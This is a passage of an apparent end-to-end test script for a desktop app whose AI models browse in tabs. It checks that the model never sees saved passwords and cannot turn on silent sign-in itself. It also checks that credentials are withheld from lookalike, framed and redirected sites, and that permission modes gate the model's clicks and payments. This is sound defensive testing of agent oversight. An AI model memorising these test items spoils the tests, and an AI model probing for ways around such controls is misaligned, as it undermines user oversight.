  await win.evaluate(() => window.conversations.browser.setShown(true));
  await win.evaluate((id) => window.conversations.browser.select(id), t1wc);
  await win.waitForTimeout(300);
  await app.evaluate(({ webContents }, id) => {
    const wc = webContents.fromId(id);
    wc.sendInputEvent({ type: "mouseDown", x: 5, y: 5, button: "left", clickCount: 1 });
    wc.sendInputEvent({ type: "mouseUp", x: 5, y: 5, button: "left", clickCount: 1 });
  }, t1wc);
  await win.waitForTimeout(300);
  check("clicking in a model's tab doesn't take it from the model", !(await call(claudeUrl, "read_page", { tabId: t1wc }))?.isError && (await tabOf(selectedChat))?.agent?.conversationId === selectedChat);
  await win.evaluate(() => window.conversations.browser.setShown(false));

  // Passwords (Figma B6, B7): you sign in, the app offers to save; the model signs in without seeing it.
  await app.evaluate(() => globalThis.testBrowserResetPasswords());
  // The sandbox repository starts clean too (a run before left its workspace's passwords there).
  {
    const sync = (args) => spawnSync(process.execPath, [path.join(root, "..", "_sync", "sync.mjs"), ...args, "--json"], { encoding: "utf8", env: launchEnv() });
    const left = JSON.parse(sync(["browser-read"]).stdout.trim().split(/\r?\n/).pop() || "{}").files ?? {};
    if (Object.keys(left).length) {
      const file = path.join(os.tmpdir(), `browser-clean-${Date.now()}.json`);
      fs.writeFileSync(file, JSON.stringify(Object.keys(left).map((p) => ({ path: p, value: null }))));
      sync(["browser-write", "--file", file]);
      fs.rmSync(file, { force: true });
    }
  }
  await win.evaluate((u) => window.conversations.browser.open(u), base + "/login");
  const loginTab = (await state()).activeId;
  await until(() => app.evaluate(({ webContents }, id) => webContents.fromId(id).getTitle() === "Sign in", loginTab));
  await win.waitForTimeout(400);
  /** You sign in: the fields filled, then a real click on Sign in (the app ignores sign-ins a page script fakes). */
  const signInAsYou = async (password) => {
    const at = await app.evaluate(({ webContents }, [id, pw]) => webContents.fromId(id).executeJavaScript(`
      (() => {
        document.getElementById("email").value = "sam@example.com";
        document.getElementById("pw").value = ${JSON.stringify(pw)};
        const r = document.getElementById("go").getBoundingClientRect();
        return { x: Math.round(r.left + r.width / 2), y: Math.round(r.top + r.height / 2) };
      })()
    `), [loginTab, password]);
    await app.evaluate(({ webContents }, [id, p]) => {
      const wc = webContents.fromId(id);
      wc.sendInputEvent({ type: "mouseDown", x: p.x, y: p.y, button: "left", clickCount: 1 });
      wc.sendInputEvent({ type: "mouseUp", x: p.x, y: p.y, button: "left", clickCount: 1 });
    }, [loginTab, at]);
  };
  await signInAsYou("wrong-pass");
  await win.waitForTimeout(2500);
  const wrongTitle = await app.evaluate(({ webContents }, id) => webContents.fromId(id).getTitle(), loginTab);
  check("a wrong password (the form is still there) is never offered for saving", wrongTitle === "Wrong password" && !(await state()).tabs.find((t) => t.id === loginTab)?.saveOffer, wrongTitle);
  await signInAsYou("correct-horse!(1)");
  const offer = await until(async () => (await state()).tabs.find((t) => t.id === loginTab)?.saveOffer ?? null);
  check("after you sign in, the app offers to save the password (no password in the window's state)", offer?.username === "sam@example.com" && offer?.update === false && !JSON.stringify(await state()).includes("correct-horse"), JSON.stringify(offer));
  await win.locator(".save-offer").waitFor();
  check("…the offer doesn't take the keyboard from the page", !(await win.evaluate(() => document.activeElement?.closest?.(".save-offer"))));
  await win.screenshot({ path: path.join(out, "browser-save-offer.png") });
  await win.locator(".save-offer button", { hasText: "Save" }).click();
  check("…Save saves it and the offer goes", !!(await until(async () => (!(await state()).tabs.find((t) => t.id === loginTab)?.saveOffer ? true : null))));
  await win.evaluate((id) => window.conversations.browser.close(id), loginTab);

  const signerUrl = await chat("claude-opus-5-5", "chat-signin", false);
  const signerTab = await tabFor(signerUrl);
  const go = (u) => call(signerUrl, "navigate", { url: u, tabId: signerTab });
  await go(base + "/login");
  const signed = await call(signerUrl, "browser_sign_in");
  check("browser_sign_in signs the model in with the saved password", !signed?.isError && !!(await until(() => app.evaluate(({ webContents }, id) => /Welcome back sam@example.com/.test(webContents.fromId(id).getTitle()), signerTab))), textOf(signed));
  check("…the model never sees the password", !textOf(signed).includes("correct-horse") && !textOf(await call(signerUrl, "read_page", { tabId: signerTab })).includes("correct-horse"));
  check("…and the tab says the app signed in for it", /Signed in for Claude/.test((await tabOf("chat-signin"))?.notice ?? ""), (await tabOf("chat-signin"))?.notice);
  await go(base + "/login-get");
  const getForm = await call(signerUrl, "browser_sign_in");
  check("a form that would send the password in the address (GET) isn't filled", getForm?.isError === true && /somewhere other/.test(textOf(getForm)), textOf(getForm));
  await go(base + "/login-elsewhere");
  const elsewhere = await call(signerUrl, "browser_sign_in");
  check("a sign-in button that sends the form to another site isn't filled", elsewhere?.isError === true && /somewhere other/.test(textOf(elsewhere)), textOf(elsewhere));
  await go(base + "/login-plain");
  const plain = await call(signerUrl, "browser_sign_in");
  await win.waitForTimeout(500);
  check("a plain form that would put the password in the address is stopped before it leaves", plain?.isError === true && passwordInAddress === 0 && !textOf(plain).includes("correct-horse"));
  await go(base + "/login-stay");
  check("on a sign-in that stays on the page, the app fills it in", !(await call(signerUrl, "browser_sign_in"))?.isError);
  await js(signerTab, `document.getElementById("show").click(); null`);
  const shownByEye = textOf(await call(signerUrl, "read_page", { tabId: signerTab })) + textOf(await call(signerUrl, "find", { query: "password field", tabId: signerTab }));
  check("a filled password shown by the site's eye is still never read", !shownByEye.includes("correct-horse"), shownByEye.slice(-300));
  check("…nor screenshotted", (await call(signerUrl, "computer", { action: "screenshot", tabId: signerTab }))?.isError === true);
  const scriptOnSaved = await call(signerUrl, "javascript_tool", { action: "javascript_exec", text: "document.title", tabId: signerTab });
  check("…nor read by a script (scripts are off)", scriptOnSaved?.isError === true);
  await go(base + "/two");
  const noForm = await call(signerUrl, "browser_sign_in");
  check("on a page with no sign-in form nothing is filled", noForm?.isError === true, textOf(noForm));

  // Signing in without asking, on a site you choose (Settings > Passwords & keys): off until you turn it on there.
  {
    const signInCards = async () => (await askedOf("chat-signin")).filter((c) => /Sign in to/.test(c.title)).length;
    const quietTitle = () => until(() => app.evaluate(({ webContents }, id) => /Welcome back/.test(webContents.fromId(id).getTitle()), signerTab));
    const quiet = await win.evaluate(async () => {
      const c = window.conversations;
      const { current } = await c.workspace.list();
      // What a chat's window, or a page in it, could try: only Settings may.
      const tried = await c.browser.quietSignIn(current, "x", true).then(() => "worked", (e) => e.message);
      return { current, tried };
    });
    check("only Settings can turn signing in without asking on", quiet.tried !== "worked", quiet.tried);
    const toolNames = ((await rpc(signerUrl, "tools/list", {})).body?.result?.tools ?? []).map((t) => t.name);
    check("no tool of the browser turns it on", toolNames.length > 5 && !toolNames.some((n) => /quiet|setting|prefer|configure/i.test(n)), toolNames.join(" "));
    const settingsOpen = app.waitForEvent("window");
    await win.evaluate(() => window.conversations.app.showSettings("passwords"));
    const sett = await settingsOpen;
    sett.setDefaultTimeout(8000);
    const quietSwitch = sett.getByRole("switch", { name: "Let chats sign in here without asking" });
    const pageOf = async (name) => {
      await sett.evaluate(() => location.reload());
      await sett.waitForTimeout(500);
      await win.evaluate(() => window.conversations.app.showSettings("passwords"));
      await sett.locator(".s-body .s-row", { hasText: name }).first().click();
      await sett.getByText("Remove password").waitFor();
    };
    await pageOf(`localhost:${server.address().port}`);
    check("a site on this PC itself doesn't offer it (a chat could run it and read the password)", (await quietSwitch.count()) === 0);
    const onPc = await sett.evaluate(async ([id, host]) => {
      const l = (await window.conversations.browser.passwords(id)).logins.find((x) => x.origin.includes(host));
      return window.conversations.browser.quietSignIn(id, l.id, true).then(() => "worked", (e) => e.message);
    }, [quiet.current, `localhost:${server.address().port}`]);
    check("…nor takes it", /without asking/.test(onPc), onPc);
    await sett.evaluate(([id, website]) => window.conversations.browser.savePassword(id, { website, username: "sam@example.com", password: "correct-horse!(1)" }), [quiet.current, shopSite]);
    await go(shopSite + "/login");
    let cards = await signInCards();
    const asking = await call(signerUrl, "browser_sign_in");
    check("off: the card asks, and names the username", (await signInCards()) === cards + 1 && /Username: sam@example\.com/.test((await askedOf("chat-signin")).at(-1)?.body ?? ""), textOf(asking));
    await pageOf(shopHost);
    check("its switch is on the password's page, off", (await quietSwitch.getAttribute("aria-checked")) === "false");
    await sett.screenshot({ path: path.join(out, "quiet-off.png") });
    await quietSwitch.click();
    await sett.getByRole("button", { name: "Keep asking" }).click();
    check("keeping it as it was leaves it off", (await quietSwitch.getAttribute("aria-checked")) === "false");
    await quietSwitch.click();
    await sett.screenshot({ path: path.join(out, "quiet-confirm.png") });
    await sett.getByRole("button", { name: "Turn on" }).click();
    check("you turn it on there", !!(await until(async () => (await quietSwitch.getAttribute("aria-checked")) === "true")));
    await sett.screenshot({ path: path.join(out, "quiet-on.png") });
    cards = await signInCards();
    await go(shopSite + "/login");
    await hold("chat-signin"); // Nobody at the PC: a card from here on stays unanswered.
    const quietly = await Promise.race([call(signerUrl, "browser_sign_in"), new Promise((r) => setTimeout(() => r(null), 15_000))]);
    check("on, and nobody at the PC: it signs in, with no card", !!quietly && !quietly.isError && !!(await quietTitle()) && (await signInCards()) === cards, textOf(quietly));
    check("…says where, and shows it on the tab", JSON.parse(textOf(quietly)).site === shopHost && /Signed in for Claude/.test((await tabOf("chat-signin"))?.notice ?? ""), textOf(quietly));
    check("…and the model never sees the password", !textOf(quietly).includes("correct-horse"));
    // (Back at the PC: the card that waits is the one for opening a page.)
    let opened = false;
    const opening = go(shopSite + "/login-elsewhere").then(() => (opened = true));
    await until(async () => {
      if (!opened && (await app.evaluate(() => !!globalThis.testBrowserPending("chat-signin")))) await answer(true, "chat-signin");
      return opened;
    });
    await opening;
    check("on: a form that sends it to another site still isn't filled", /somewhere other/.test(textOf(await call(signerUrl, "browser_sign_in"))));
    for (const [what, address] of [["a lookalike address", lookalike + "/login"], ["the site inside another site's frame", lookalike + "/login-framed"], ["a redirect to another site", shopSite + "/login-moved"]]) {
      await go(address);
      await win.waitForTimeout(300);
      const r = await call(signerUrl, "browser_sign_in");
      const filled = await js(signerTab, `document.querySelector("input[type=password]")?.value ?? ""`);
      check(`on: ${what} gets nothing`, r?.isError === true && /no saved password/.test(textOf(r)) && !filled && !(await titleOf(signerTab)).includes("Welcome"), `${textOf(r)} ${filled}`);
    }
    await setMode("chat-signin", "plan");
    await go(shopSite + "/login");
    check("on: Plan still refuses", (await call(signerUrl, "browser_sign_in"))?.isError === true);
    await setMode("chat-signin", "default");
    await prefs({ setting: "signInForModels", value: false });
    check("on: with signing in for models off altogether it refuses", /Signing in for models is off/.test(textOf(await call(signerUrl, "browser_sign_in"))));
    await prefs({ setting: "signInForModels", value: true });
    let quietRuns = 0;
    cards = await signInCards();
    for (; quietRuns < 12 && (await signInCards()) === cards; quietRuns++) {
      await go(shopSite + "/login");
      await call(signerUrl, "browser_sign_in");
    }
    check("on: over and over, it comes back to asking", quietRuns < 12, String(quietRuns));
    await quietSwitch.click();
    check("off again needs no confirmation", !!(await until(async () => (await quietSwitch.getAttribute("aria-checked")) === "false")));
    await go(shopSite + "/login");
    cards = await signInCards();
    await call(signerUrl, "browser_sign_in");
    check("off again: the card asks", (await signInCards()) === cards + 1);
    await sett.close();
  }
  await app.evaluate(() => globalThis.testBrowserRelease("chat-signin"));
  await win.evaluate((id) => window.conversations.browser.close(id), signerTab);

  // Between this workspace's PCs (B14, B15): the PCs, the recovery phrase, and a PC asking to be let in.
  const engine = (args) => {
    const r = spawnSync(process.execPath, [path.join(root, "..", "_sync", "sync.mjs"), ...args, "--json"], { encoding: "utf8", env: launchEnv() });
    try { return JSON.parse(r.stdout.trim().split("\n").pop()); } catch { return { ok: false, err: r.stderr }; }
  };
  const upload = (changes) => {
    const file = path.join(os.tmpdir(), `browser-e2e-${Math.random().toString(36).slice(2)}.json`);
    fs.writeFileSync(file, JSON.stringify(changes));
    const w = engine(["browser-write", "--file", file]);
    fs.rmSync(file, { force: true });
    return w.ok;
  };
  /**
   * Another PC asking to be let in, as that PC would do it: its key and a commitment to its number
   * first; once the app answers, its number (then both show the same code).
   */
  const otherPc = (name) => {
    const pub = generateKeyPairSync("x25519").publicKey.export({ type: "spki", format: "der" }).toString("base64");
    const nonce = Math.random().toString(36).slice(2) + Math.random().toString(36).slice(2);
    const id = "pc" + Math.random().toString(36).slice(2, 12);
    const commit = createHash("sha256").update(`conversations pairing commit|${pub}|${nonce}`).digest("hex");
    const ok = upload([{ path: `requests/${id}.json`, value: { name, pub, commit, at: new Date().toISOString() } }]);
    /** Once the app has answered: this PC's number goes up, and the code both show. */
    const reveal = async () => {
      const answer = await until(() => engine(["browser-read"]).files?.[`answers/${id}.json`] ?? null, 60_000);
      if (!answer || answer.for !== pub) return null;
      upload([{ path: `reveals/${id}.json`, value: { nonce, for: pub, at: new Date().toISOString() } }]);
      // The same four words the app shows (vault.ts pairingCode).
      const bits = createHash("sha256").update(`conversations pairing words|${pub}|${answer.pub}|${nonce}|${answer.nonce}`).digest().readBigUInt64BE(0) >> 20n;
      return [3, 2, 1, 0].map((i) => BIP39[Number((bits >> BigInt(i * 11)) & 2047n)]).join(" ");
    };
    return { id, ok, reveal };
  };
  {
    const opened = app.waitForEvent("window");
    await win.evaluate(() => window.conversations.app.showSettings("browser"));
    const st = await opened;
    // Google accounts (B5b): none signed in to in this test profile, so Google isn't asked.
    const google = st.locator(".s-group", { hasText: "Signed in to Google in the browser" });
    await google.waitFor();
    check("a workspace's browser settings offer to add a Google account (signed in to by you, on Google's page)", (await google.getByRole("button", { name: "Add account" }).count()) === 1 && (await google.getByRole("button", { name: /Sign out/ }).count()) === 0);
    await st.locator(".sb-item", { hasText: "PCs & phones" }).click();
    const phraseRow = st.getByRole("button", { name: /^Recovery phrase/ });
    await phraseRow.waitFor({ timeout: 60_000 });
    check("PCs & phones lists your PCs", (await st.locator(".s-group", { hasText: "To add one, install Pigeon there" }).locator(".s-row").count()) >= 1);
    await phraseRow.click();
    // (One is set from a run before this: it asks first.)
    await st.getByRole("button", { name: "Make a new one" }).click({ timeout: 1500 }).catch(() => {});
    await st.locator("ol.s-words li").first().waitFor();
    check("a new recovery phrase is 12 words, shown once", (await st.locator("ol.s-words li").count()) === 12);
    await st.screenshot({ path: path.join(out, "browser-recovery-phrase.png") });
    await st.getByRole("button", { name: "I’ve written them down" }).click();
    await st.getByRole("dialog").waitFor({ state: "detached", timeout: 60_000 });
    check("…kept once you say you've written it down", !!(await until(async () => ((await phraseRow.textContent()) ?? "").includes("Set ") || null)));
    const files = engine(["browser-read"]).files ?? {};
    check("…and the repository has it sealed (no word of it in plain text)", !!files["recovery.json"] && !JSON.stringify(files).includes("harbour lantern"));

    const nosy = otherPc("Laptop");
    await win.waitForTimeout(500);
    await (await app.browserWindow(st)).evaluate((w) => w.reload());
    await st.locator(".sb-item", { hasText: "PCs & phones" }).click();
    const asking = (name) => st.locator(".s-group", { hasText: "Asking to be let in" }).getByRole("button", { name: new RegExp(`^${name}`) });
    const letIn = (name) => st.getByRole("dialog", { name: `Let ${name} in?` });
    await asking("Laptop").waitFor({ timeout: 60_000 });
    await win.waitForTimeout(6000);
    await asking("Laptop").click();
    const card = letIn("Laptop");
    check(
      "a PC asking to be let in isn't answered (no chance at the words) until you click Show the words",
      (await card.getByRole("button", { name: "They match" }).count()) === 0 && !engine(["browser-read"]).files?.[`answers/${nosy.id}.json`],
    );
    await card.getByRole("button", { name: "Show the words" }).click();
    const nosyCode = await nosy.reveal();
    const shownCode = await until(async () => {
      const t = (await card.locator(".s-words-four li").allTextContents()).join(" ");
      return /^[a-z]+( [a-z]+){3}$/.test(t) ? t : null;
    }, 60_000);
    check("…once it is answered and reveals its number, both PCs show the same words", nosy.ok && !!nosyCode && shownCode === nosyCode, `${shownCode} vs ${nosyCode}`);
    await st.screenshot({ path: path.join(out, "browser-pc-request.png") });
    await card.getByRole("button", { name: "Not me" }).click();
    await asking("Laptop").waitFor({ state: "detached", timeout: 60_000 });
    check("…Not me sends it away", !engine(["browser-read"]).files?.[`requests/${nosy.id}.json`]);
    const friend = otherPc("Uni PC");
    await (await app.browserWindow(st)).evaluate((w) => w.reload());
    await st.locator(".sb-item", { hasText: "PCs & phones" }).click();
    await asking("Uni PC").waitFor({ timeout: 60_000 });
    await asking("Uni PC").click();
    const card2 = letIn("Uni PC");
    await card2.getByRole("button", { name: "Show the words" }).click();
    await friend.reveal();
    await card2.getByRole("button", { name: "They match" }).and(st.locator(":enabled")).waitFor({ timeout: 60_000 });
    await card2.getByRole("button", { name: "They match" }).click();
    await asking("Uni PC").waitFor({ state: "detached", timeout: 60_000 });
    const after = engine(["browser-read"]).files ?? {};
    // Import (B9a, B9b): a file Chrome exported; the window never gets a password.
    {
      const csv = path.join(os.tmpdir(), `Chrome Passwords ${Date.now()}.csv`);
      fs.writeFileSync(csv, "name,url,username,password,note\nimport-one,https://import-one.example/login,me@example.com,import-secret-1,\nimport-two,https://import-two.example,,import-secret-2,\n");
      await app.evaluate(({ dialog }, file) => {
        dialog.showOpenDialog = async () => ({ canceled: false, filePaths: [file] });
      }, csv);
      await st.locator(".sb-item", { hasText: "Passwords & keys" }).click();
      await st.getByRole("button", { name: "Import, export and reset" }).click();
      await st.getByRole("button", { name: /^Import passwords/ }).click();
      const dlg = st.getByRole("dialog", { name: "Import passwords" });
      await dlg.waitFor();
      await dlg.getByRole("button", { name: "From" }).or(dlg.getByRole("combobox", { name: "From" })).first().click();
      check("Import knows the browsers and other apps", (await st.getByRole("option").count()) === 4);
      await st.getByRole("option", { name: "Firefox" }).click();
      check("Import explains the chosen browser's own Export passwords", ((await dlg.textContent()) ?? "").includes("In Firefox: Passwords") && !((await dlg.textContent()) ?? "").includes("Google Password Manager"));
      await st.waitForTimeout(500);
      await st.screenshot({ path: path.join(out, "browser-import-pick.png") });
      await dlg.getByRole("button", { name: "Choose file…" }).click();
      await dlg.getByRole("button", { name: "Import 2 passwords" }).waitFor({ timeout: 20_000 });
      const html = await st.content();
      check("…the chosen file is counted in the window without any of its passwords", ((await dlg.textContent()) ?? "").includes("2 passwords") && !html.includes("import-secret"));
      await st.screenshot({ path: path.join(out, "browser-import-chosen.png") });
      await dlg.getByRole("button", { name: "Import 2 passwords" }).click();
      await dlg.waitFor({ state: "detached", timeout: 20_000 });
      const done = await st.getByRole("status").filter({ hasText: "imported" }).textContent();
      check("…Import saves them and the file goes to the Recycle Bin", /2 passwords imported/.test(done ?? "") && !fs.existsSync(csv), done);
      await st.getByRole("button", { name: /^Back/ }).click();
      check("…and they're listed", (await st.getByText("import-one.example").count()) > 0);
    }
    check("…Approve sends that PC the keys, sealed to what both PCs said", !!after[`grants/${friend.id}.json`] && !after[`requests/${friend.id}.json`] && !after[`answers/${friend.id}.json`], Object.keys(after).join(", "));
    await (await app.browserWindow(st)).evaluate((w) => w.close());
  }

  // Browser settings open straight on the workspace chosen in the sidebar (this window's).
  const nextWindow = app.waitForEvent("window");
  await win.evaluate(() => window.conversations.app.showSettings("browser"));
  const settings = await nextWindow;
  await settings.getByRole("button", { name: /^Sites/ }).waitFor();
  check("Browser settings open straight on this workspace (no list to pick from)", (await settings.locator(".s-browser-workspace").count()) === 0 && (await settings.getByRole("combobox", { name: "Workspace" }).count()) === 1);
  await settings.getByRole("button", { name: /^Sites/ }).click();
  await settings.getByRole("button", { name: "Add site" }).click();
  await settings.getByRole("dialog").getByRole("textbox", { name: "Address" }).fill(base);
  await settings.getByRole("dialog").getByRole("button", { name: "Block", exact: true }).click();
  const siteRow = settings.getByRole("combobox", { name: base }).or(settings.getByRole("button", { name: base })).first();
  await siteRow.getByText("Blocked", { exact: true }).waitFor();
  check("a workspace site block takes effect in a model's existing tab", (await call(claudeUrl, "read_page", { tabId: t1wc }))?.isError === true);
  check("the same workspace can still open that site manually", await win.evaluate((url) => window.conversations.browser.open(url), base + "/two"));
  const manualId = (await state()).activeId;
  await win.evaluate((id) => window.conversations.browser.close(id), manualId);
  await siteRow.click();
  await settings.getByRole("option", { name: "Remove from the list" }).click();
  await siteRow.waitFor({ state: "detached" });
  await (await app.browserWindow(settings)).evaluate((window) => window.close());

  // 13. Your tab stays yours: a model's new tab opens behind it
  await win.evaluate(() => window.conversations.browser.setShown(true));
  await win.evaluate((id) => window.conversations.browser.select(id), t2.id);
  const mineBefore = (await state()).activeId;
  const thirdUrl = await chat("claude-sonnet-5-5", "chat-third", false);
  const thirdTabId = await tabFor(thirdUrl);
  await call(thirdUrl, "navigate", { url: `${base}/two`, tabId: thirdTabId });
  check("a model's new tab doesn't take over the tab you're looking at", (await state()).activeId === mineBefore && !!(await tabOf("chat-third")));

  // Closing a chat cancels work already queued under its key.
  await hold("chat-third");
  const pendingOpen = call(thirdUrl, "navigate", { url: `${base}/form`, tabId: thirdTabId });
  await pending("chat-third");
  const queuedOpen = call(thirdUrl, "navigate", { url: `${base}/cover`, tabId: thirdTabId });
  await app.evaluate(() => globalThis.testBrowserRelease("chat-third"));
  check("a closed chat cannot act on pending or queued navigations", (await pendingOpen)?.isError === true && (await queuedOpen)?.isError === true);
  await win.waitForTimeout(200);
  check("a closed chat's tab loses its logo", (await inChat("chat-third")).tabs.every((t) => t.agent?.conversationId !== "chat-third"));
  check("…and its address no longer acts", (await call(thirdUrl, "read_page", { tabId: thirdTabId }))?.isError === true);
  const againUrl = await chat("claude-sonnet-5-5", "chat-third", false);
  const back = JSON.parse(textOf(await call(againUrl, "tabs_context_mcp")));
  check("the same conversation, opened again, gets its tab back", back.availableTabs?.[0]?.tabId === thirdTabId, JSON.stringify(back));

  // 16. The permission modes (as Claude in Chrome's): Ask first, a plan (acceptEdits), Auto, Plan,
  // no restrictions, allowed sites.
  const shop = other + "/shop";
  const shopRefs = async (url, tabId) => {
    const t = textOf(await call(url, "read_page", { tabId }));
    return { details: refIn(t, "button", "Show details"), pay: refIn(t, "button", "Pay now") };
  };
  const clickIn = async (url, tabId, which) => call(url, "computer", { action: "left_click", ref: (await shopRefs(url, tabId))[which], tabId });

  // Ask first: every action asks, each time.
  const askUrl = await chat("claude-opus-5-5", "chat-askfirst", "default");
  const askTab = await tabFor(askUrl);
  await call(askUrl, "navigate", { url: shop, tabId: askTab });
  await clickIn(askUrl, askTab, "details");
  await clickIn(askUrl, askTab, "details");
  let asked = await askedOf("chat-askfirst");
  check("Ask first: opening and each click ask, every time", asked.length === 3 && /^Open 127\.0\.0\.1/.test(asked[0].title) && /^Click Show details on 127/.test(asked[1].title) && /^Click Show details/.test(asked[2].title), JSON.stringify(asked));
  const askPlan = await call(askUrl, "update_plan", { domains: ["127.0.0.1"], approach: ["Look"] });
  check("…and update_plan there says a plan isn't used", !askPlan?.isError && /Ask first/.test(textOf(askPlan)) && (await askedOf("chat-askfirst")).length === 3, textOf(askPlan));

  // A plan (acceptEdits): one card with the sites and the approach; then no asks there.
  const planUrl = await chat("claude-opus-5-5", "chat-plan", "acceptEdits");
  const planTab = await tabFor(planUrl);
  await call(planUrl, "navigate", { url: shop, tabId: planTab });
  asked = await askedOf("chat-plan");
  check("acceptEdits: before a plan, actions ask", asked.length === 1 && /No plan/.test(asked[0].why ?? ""), JSON.stringify(asked));
  await hold("chat-plan");
  const deniedPlan = call(planUrl, "update_plan", { domains: ["127.0.0.1"], approach: ["Open the shop", "Look at the details"] });
  await pending("chat-plan");
  await answer(false, "chat-plan");
  check("…a declined plan is told to the model", /didn't approve this plan/.test(textOf(await deniedPlan)));
  await hold("chat-plan");
  const planCall = call(planUrl, "update_plan", { domains: ["127.0.0.1", "https://www.example.org/x"], approach: ["Open the shop", "Look at the details"] });
  const planCard = await pending("chat-plan");
  check("…the plan's card shows its sites and approach", /^Act on 127\.0\.0\.1, www\.example\.org \(and their subdomains\) with this plan/.test(planCard?.title ?? "") && /- 127\.0\.0\.1/.test(planCard?.body ?? "") && /- Look at the details/.test(planCard?.body ?? ""), JSON.stringify(planCard));
  await answer(true, "chat-plan");
  check("…and once approved the model is told", /approved the plan/.test(textOf(await planCall)));
  const planAsked = (await askedOf("chat-plan")).length;
  await clickIn(planUrl, planTab, "details");
  await clickIn(planUrl, planTab, "pay");
  check("…then actions on the plan's sites go ahead without asking (paying too)", (await askedOf("chat-plan")).length === planAsked && (await titleOf(planTab)) === "Paid");
  await call(planUrl, "navigate", { url: `${base}/two`, tabId: planTab });
  asked = await askedOf("chat-plan");
  check("…but a site outside the plan asks", asked.length === planAsked + 1 && /isn't one of the sites in the plan/.test(asked.at(-1).why ?? ""), JSON.stringify(asked.at(-1)));
  await call(planUrl, "navigate", { url: shop, tabId: planTab });
  const beforeSwitch = (await askedOf("chat-plan")).length;
  await setMode("chat-plan", "default");
  await call(planUrl, "read_page", { tabId: planTab });
  await setMode("chat-plan", "acceptEdits");
  await clickIn(planUrl, planTab, "details");
  check("…and the plan ends when the chat's mode changes", (await askedOf("chat-plan")).length === beforeSwitch + 1, JSON.stringify((await askedOf("chat-plan")).slice(-1)));

  // Auto: nothing asks, except paying, buying or deleting.
  const autoUrl = await chat("claude-opus-5-5", "chat-auto", true);
  const autoTab = await tabFor(autoUrl);
  await call(autoUrl, "navigate", { url: shop, tabId: autoTab });
  const autoClick = await clickIn(autoUrl, autoTab, "details");
  check("Auto: opening and clicking go ahead without asking", !autoClick?.isError && /Looked/.test(textOf(autoClick)) && (await askedOf("chat-auto")).length === 0, JSON.stringify(await askedOf("chat-auto")));
  await clickIn(autoUrl, autoTab, "pay");
  asked = await askedOf("chat-auto");
  check("…but Pay now asks even on Auto, saying why", asked.length === 1 && /^Click Pay now/.test(asked[0].title) && /Asks even on Auto: this pays/.test(asked[0].why ?? ""), JSON.stringify(asked));

  // Plan mode: reading works, actions are refused.
  await setMode("chat-auto", "plan");
  const planRead = await call(autoUrl, "read_page", { tabId: autoTab, filter: "interactive" });
  const planFind = await call(autoUrl, "find", { query: "details button", tabId: autoTab });
  const planShot = await call(autoUrl, "computer", { action: "screenshot", tabId: autoTab });
  check("Plan mode: reading, finding and screenshots still work", !planRead?.isError && !planFind?.isError && !planShot?.isError, textOf(planRead).slice(0, 100));
  const planClick = await clickIn(autoUrl, autoTab, "details");
  const planNav = await call(autoUrl, "navigate", { url: `${other}/two`, tabId: autoTab });
  check("…but clicking and navigating are refused as read only", planClick?.isError === true && /Plan mode: read only/.test(textOf(planClick)) && planNav?.isError === true && /Plan mode/.test(textOf(planNav)), textOf(planClick));
  check("…without a card", (await askedOf("chat-auto")).length === 1);

  // An allowed site never asks, in any mode.
  await prefs({ site: other, access: "allow" });
  const allowUrl = await chat("claude-opus-5-5", "chat-allowed", "default");
  const allowTab = await tabFor(allowUrl);
  await call(allowUrl, "navigate", { url: shop, tabId: allowTab });
  await clickIn(allowUrl, allowTab, "pay");
  check("an allowed site never asks, even on Ask first", (await askedOf("chat-allowed")).length === 0 && (await titleOf(allowTab)) === "Paid", JSON.stringify(await askedOf("chat-allowed")));
  await prefs({ site: other, access: null });

  // No restrictions: nothing asks, in any mode (blocked sites stay refused).
  await prefs({ setting: "noRestrictions", value: true });
  const freeUrl = await chat("claude-opus-5-5", "chat-free", "default");
  const freeTab = await tabFor(freeUrl);
  await call(freeUrl, "navigate", { url: shop, tabId: freeTab });
  await clickIn(freeUrl, freeTab, "pay");
  check("with no restrictions nothing asks, not even Pay now on Ask first", (await askedOf("chat-free")).length === 0 && (await titleOf(freeTab)) === "Paid", JSON.stringify(await askedOf("chat-free")));
  await prefs({ site: other, access: "block" });
  check("…a blocked site is still refused", (await call(freeUrl, "navigate", { url: `${other}/two`, tabId: freeTab }))?.isError === true);
  await prefs({ site: other, access: null });
  await prefs({ setting: "noRestrictions", value: false });
  // Auto's checks that don't stop at the first look: frames, keys that move on, where an action goes.
  const revUrl = await chat("claude-opus-5-5", "chat-review", true);
  const revTab = await tabFor(revUrl);
  await call(revUrl, "navigate", { url: `${base}/framed`, tabId: revTab });
  await until(async () => (await js(revTab, "document.querySelector('iframe').contentWindow ? 1 : 0")) && (await app.evaluate(({ webContents }, id) => webContents.fromId(id).mainFrame.framesInSubtree.some((f) => f.url.includes("frame-inner")), revTab)));
  const frameRef = refIn(textOf(await call(revUrl, "read_page", { tabId: revTab })), "iframe", /.*/);
  await prefs({ site: other, access: "block" });
  const intoBlocked = await call(revUrl, "computer", { action: "left_click", ref: frameRef, tabId: revTab });
  check("a click into a frame from a blocked site is refused", intoBlocked?.isError === true && /blocked/.test(textOf(intoBlocked)) && (await titleOf(revTab)) === "Framed", textOf(intoBlocked));
  await prefs({ site: other, access: null });
  const intoFrame = await call(revUrl, "computer", { action: "left_click", ref: frameRef, tabId: revTab });
  asked = await askedOf("chat-review");
  check("…a click into another site's frame asks even on Auto, naming the frame's site", !intoFrame?.isError && asked.length === 1 && /^Click inside the frame from 127\.0\.0\.1/.test(asked[0].title), JSON.stringify(asked));
  await call(revUrl, "navigate", { url: `${base}/framed-own`, tabId: revTab });
  const ownFrame = refIn(textOf(await call(revUrl, "read_page", { tabId: revTab })), "iframe", /.*/);
  await call(revUrl, "computer", { action: "left_click", ref: ownFrame, tabId: revTab });
  asked = await askedOf("chat-review");
  check("…and so does one the page wrote itself, and the click lands in it", asked.length === 2 && /^Click inside the frame from localhost/.test(asked[1].title) && !!(await until(async () => (await titleOf(revTab)) === "Frame clicked")), JSON.stringify(asked));
  await call(revUrl, "navigate", { url: `${base}/tabpay`, tabId: revTab });
  const tp = textOf(await call(revUrl, "read_page", { tabId: revTab }));
  await call(revUrl, "computer", { action: "left_click", ref: refIn(tp, "textbox", "Search"), tabId: revTab });
  const before16 = (await askedOf("chat-review")).length;
  await call(revUrl, "computer", { action: "key", text: "Tab Enter", tabId: revTab });
  asked = await askedOf("chat-review");
